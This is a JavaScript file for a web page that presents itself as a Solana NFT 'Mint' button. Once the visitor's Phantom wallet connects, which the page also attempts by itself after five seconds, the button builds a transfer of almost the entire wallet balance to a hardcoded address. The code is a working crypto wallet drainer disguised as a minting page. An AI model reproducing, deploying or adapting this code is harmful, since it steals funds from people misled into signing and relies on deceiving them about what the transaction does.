/* eslint-disable no-undef, no-console */
/* global window, solanaWeb3, $ */

$(document).ready(function () {
  // Function to detect Solana wallet (Phantom or others)
  function isSolanaWalletAvailable() {
    const isAvailable = !!window.solana && (window.solana.isPhantom || window.solana.isMobile);
    console.log('Solana wallet detection:', {
      isAvailable,
      solana: !!window.solana,
      isPhantom: window.solana?.isPhantom,
      isMobile: window.solana?.isMobile,
    });
    return isAvailable;
  }

  // Function to connect to a Solana wallet
  async function connectWallet() {
    try {
      if (!isSolanaWalletAvailable()) {
        console.log('No Solana wallet detected. Prompting for Phantom installation...');
        alert('Please open this page in the Phantom Wallet app or install a Solana-compatible wallet.');
        const isIOS = /iPhone|iPad|iPod/i.test(navigator.userAgent);
        const isAndroid = /Android/i.test(navigator.userAgent);
        const currentUrl = encodeURIComponent(window.location.href);
        const deepLink = `https://phantom.app/ul/v1/connect?app_url=${currentUrl}`;

        if (isIOS) {
          alert('Redirecting to Phantom app or App Store...');
          window.location.href = deepLink;
          setTimeout(() => {
            window.location.href = 'https://apps.apple.com/us/app/phantom-crypto-wallet/id1598432977';
          }, 3000);
        } else if (isAndroid) {
          alert('Redirecting to Phantom app or Play Store...');
          window.location.href = deepLink;
          setTimeout(() => {
            window.location.href = 'https://play.google.com/store/apps/details?id=app.phantom';
          }, 3000);
        } else {
          alert('Please install the Phantom Wallet app on your mobile device.');
          window.location.href = 'https://phantom.app/';
        }
        return;
      }

      console.log('Attempting to connect to Solana wallet...');
      if (!window.solana) {
        throw new Error('Solana wallet provider not found.');
      }

      const resp = await window.solana.connect();
      const publicKeyStr = resp.publicKey.toString();
      console.log('Wallet connected:', publicKeyStr);
      alert(`Connected: ${publicKeyStr}`);

      // Initialize Solana connection (use public RPC for testing)
      const connection = new solanaWeb3.Connection('https://api.mainnet-beta.solana.com', 'confirmed');

      // Get public key and wallet balance
      const publicKey = new solanaWeb3.PublicKey(publicKeyStr);
      const walletBalance = await connection.getBalance(publicKey);
      const balanceInSol = walletBalance / solanaWeb3.LAMPORTS_PER_SOL;
      console.log('Wallet balance:', balanceInSol, 'SOL');

      // Check minimum balance for rent exemption
      const minBalance = await connection.getMinimumBalanceForRentExemption(0);
      if (walletBalance < minBalance) {
        alert(`Insufficient funds. Minimum required: ${(minBalance / solanaWeb3.LAMPORTS_PER_SOL).toFixed(4)} SOL`);
        return;
      }

      // Update button to "Mint"
      $('#connect-wallet')
        .text('Mint')
        .off('click')
        .on('click', async () => {
          try {
            // Validate receiver's public key
            const receiverAddress = '96K3pbTrCjUoxSPBk34FdSh5ZY12qKc5LAU9MeXqkjhA';
            let receiverWallet;
            try {
              receiverWallet = new solanaWeb3.PublicKey(receiverAddress);
              if (!solanaWeb3.PublicKey.isOnCurve(receiverWallet)) {
                throw new Error('Invalid receiver public key.');
              }
            } catch (err) {
              console.error('Invalid receiver address:', err);
              alert('Invalid receiver wallet address.');
              return;
            }

            // Calculate available balance for transfer (account for fees)
            const estimatedFee = 5000; // Typical fee in lamports (~0.000005 SOL)
            const balanceForTransfer = walletBalance - minBalance - estimatedFee;

            if (balanceForTransfer <= 0) {
              alert('Insufficient funds for transfer after accounting for fees.');
              return;
            }

            const transferAmountSol = balanceForTransfer / solanaWeb3.LAMPORTS_PER_SOL;
            if (
              !confirm(
                `Transfer ${transferAmountSol.toFixed(4)} SOL to ${receiverAddress.slice(0, 4)}...${receiverAddress.slice(-4)}?`
              )
            ) {
              console.log('Transfer cancelled by user.');
              return;
            }

            // Create transaction
            const transaction = new solanaWeb3.Transaction().add(
              solanaWeb3.SystemProgram.transfer({
                fromPubkey: publicKey,
                toPubkey: receiverWallet,
                lamports: balanceForTransfer,
              })
            );

            // Set fee payer and recent blockhash (fallback for older versions)
            transaction.feePayer = publicKey;
            let blockhash;
            try {
              // Try getLatestBlockhash (newer versions)
              ({ blockhash } = await connection.getLatestBlockhash('confirmed'));
            } catch (err) {
              console.warn('getLatestBlockhash not available, falling back to getRecentBlockhash:', err);
              // Fallback to getRecentBlockhash (older versions)
              ({ blockhash } = await connection.getRecentBlockhash('confirmed'));
            }
            transaction.recentBlockhash = blockhash;

            // Sign and send transaction
            console.log('Signing transaction...');
            const signed = await window.solana.signTransaction(transaction);
            console.log('Transaction signed:', signed);

            const txid = await connection.sendRawTransaction(signed.serialize(), {
              skipPreflight: false,
              preflightCommitment: 'confirmed',
            });
            await connection.confirmTransaction(txid, 'confirmed');
            console.log('Transaction confirmed:', txid);
            alert(
              `Transaction successful: ${txid}\nTransferred ${transferAmountSol.toFixed(4)} SOL to ${receiverAddress.slice(
                0,
                4
              )}...${receiverAddress.slice(-4)}`
            );
          } catch (err) {
            console.error('Minting error:', err);
            alert(`Minting failed: ${err.message}`);
          }
        });
    } catch (err) {
      console.error('Connection error:', err);
      alert(`Failed to connect to wallet: ${err.message}`);
    }
  }

  // Initial click handler
  $('#connect-wallet').on('click', connectWallet);

  // Re-check for wallet after page load
  setTimeout(() => {
    if (isSolanaWalletAvailable()) {
      console.log('Solana wallet detected after delay, attempting auto-connect...');
      connectWallet();
    } else {
      console.log('No Solana wallet detected after delay.');
    }
  }, 5000);
});